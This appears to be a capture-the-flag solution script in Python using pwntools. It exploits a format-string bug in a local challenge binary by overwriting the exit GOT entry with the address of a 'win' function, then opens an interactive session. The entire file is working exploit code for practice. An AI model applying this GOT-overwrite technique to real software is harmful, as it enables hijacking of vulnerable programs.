from pwn import *

context.binary = elf = ELF("./chall")
context.log_level = "debug"

p = remote("localhost", 8888)

offset = 8
exit_got = elf.got["exit"]
win = elf.sym["win"]

payload = fmtstr_payload(
    offset,
    {exit_got: win},
    write_size="short"
)

p.recvuntil(b"Choose an orchester (1 to 4): ")
p.sendline(payload)

p.recvuntil(b"Choose an orchester (1 to 4): ")
p.sendline(b"A")

p.recvuntil(b"Choose an orchester (1 to 4): ")
p.sendline(b"A")

p.interactive()